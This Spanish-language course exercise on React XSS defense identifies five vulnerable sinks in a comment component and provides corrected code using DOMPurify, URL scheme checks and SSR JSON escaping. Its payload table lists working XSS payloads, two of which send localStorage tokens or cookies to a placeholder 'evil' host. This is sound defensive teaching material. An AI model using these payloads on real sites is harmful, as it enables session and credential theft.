![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-V%20XSS-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-7%20Defensa%20React-green)
![Tipo](https://img.shields.io/badge/Tipo-Revisi%C3%B3n%20de%20c%C3%B3digo-informational)

# ⚛️ Objetivo 7 — Ejercicio de Defensa React: `dangerouslySetInnerHTML` y URLs peligrosas

> ℹ️ **Nota:** Entrega del **Módulo V** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 1️⃣ Puntos vulnerables (cinco) y clasificación

React **escapa por defecto** todo lo que va entre llaves `{}`, pero el componente usa todas las "puertas traseras":

| # | Código | Clasificación | Por qué React no lo bloquea |
|---|---|---|---|
| **A** | `dangerouslySetInnerHTML={{ __html: comment.body }}` | **HTML inyectado** | El nombre lo dice: inserta HTML **crudo sin escapar**. React asume que vos ya lo saneaste. |
| **B** | `<a href={comment.website}>` | **URL con esquema `javascript:`** | React **no valida el esquema** del href; solo **emite una advertencia** en consola (`A future version of React will block javascript: URLs…`) pero hoy lo renderiza. |
| **C** | `bioRef.current.innerHTML = comment.authorBio` | **Acceso directo al DOM** | Es DOM nativo, **fuera de React** → sin escape. Sink clásico. |
| **D** | `eval(comment.formula)` | **Evaluación de código** | `eval` ejecuta un string arbitrario del usuario. No es XSS "de render" sino **ejecución directa** de código. |
| **E** | SSR: `window.__INITIAL_STATE__ = ${JSON.stringify(initialState)}` | **Estado inicial incrustado en HTML** | Si el estado contiene `</script>`, **cierra el `<script>`** y lo que sigue se interpreta como HTML → XSS. `JSON.stringify` no escapa `<`. |

### Payloads

| # | Entrada | Payload |
|---|---|---|
| A | `comment.body` | `<img src=x onerror="fetch('//evil/?c='+localStorage.token)">` |
| B | `comment.website` | `javascript:alert(document.domain)` |
| C | `comment.authorBio` | `<img src=x onerror=alert(1)>` |
| D | `comment.formula` | `fetch('//evil/?c='+document.cookie)` (o cualquier JS) |
| E | `initialState` (algún campo) | `</script><script>alert(document.domain)</script>` |

---

## 2️⃣ Componente corregido

### `CommentCard.jsx`

```jsx
import DOMPurify from 'dompurify';

function safeUrl(value) {
  try {
    const u = new URL(value, window.location.origin);
    return (u.protocol === 'http:' || u.protocol === 'https:') ? u.href : '#';
  } catch {
    return '#';
  }
}

export default function CommentCard({ comment }) {
  // (A) HTML enriquecido: sanitizar con DOMPurify (lista blanca) JUSTO antes de renderizar
  const cleanBody = DOMPurify.sanitize(comment.body, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
    ALLOWED_ATTR: []
  });

  return (
    <article>
      <h3>{comment.author}</h3>

      {/* (A) ya saneado */}
      <div dangerouslySetInnerHTML={{ __html: cleanBody }} />

      {/* (B) URL validada a http/https */}
      <a href={safeUrl(comment.website)} rel="noopener noreferrer nofollow">
        Sitio web del autor
      </a>

      {/* (C) bio como TEXTO con llaves -> React la escapa (sin ref/innerHTML) */}
      <div>{comment.authorBio}</div>

      {/* (D) eliminado: nada de eval/new Function sobre datos del usuario.
          Si hay que calcular una fórmula, usar un parser seguro (mathjs), no eval. */}
    </article>
  );
}
```

### `server-render.js`

```js
export function renderPage(appHtml, initialState) {
  // (E) escapar '<' para que un </script> en el estado no cierre el bloque
  const safeJson = JSON.stringify(initialState).replace(/</g, '\\u003c');
  return `<!DOCTYPE html>
<html>
  <body>
    <div id="root">${appHtml}</div>
    <script>window.__INITIAL_STATE__ = ${safeJson};</script>
    <script src="/bundle.js"></script>
  </body>
</html>`;
}
```

> Nota: `appHtml` debe venir del render de React (que escapa su contenido); nunca concatenar datos del usuario crudos en la plantilla del SSR.

---

## 3️⃣ ¿Por qué no alcanza con sanitizar UNA vez al guardar?

- El dato puede entrar por **otra vía** (otro endpoint, import, migración, API directa) que **saltee** la sanitización de guardado → quedaría HTML sucio en la BD.
- La librería de sanitización **evoluciona** (nuevos bypasses se corrigen en versiones nuevas): sanitizar **al renderizar** usa la versión actual, mientras que lo guardado quedó fijado con la vieja.
- El **contexto de render** puede cambiar (hoy `[innerHTML]`, mañana un `href`): sanitizar al renderizar permite aplicar la regla correcta del contexto.
- Por eso: **sanitizar/codificar al renderizar** (y, si se quiere, también al guardar como defensa en profundidad). Nunca confiar en un único saneo histórico.

---

## 4️⃣ Bonus — JWT en `localStorage` vs cookie `HttpOnly`

Si el token JWT está en **`localStorage`**, **cualquier XSS puede leerlo** (`localStorage.getItem('token')`) y **robarlo** → el atacante usa la sesión desde cualquier lado. Con una **cookie `HttpOnly`**, el JS **no puede leer** el token (corta el robo directo), aunque el XSS igual puede hacer requests autenticados mismo-origen.

Se relaciona con el **Objetivo 1 del Módulo III** (cookies vs JWT): la recomendación era **no guardar tokens en `localStorage`**, usar cookie endurecida (`HttpOnly` + `Secure` + `SameSite`) para que un XSS no se lleve el token. El XSS sigue siendo el problema de fondo, pero `localStorage` **amplifica** su impacto (exfiltración trivial del token).
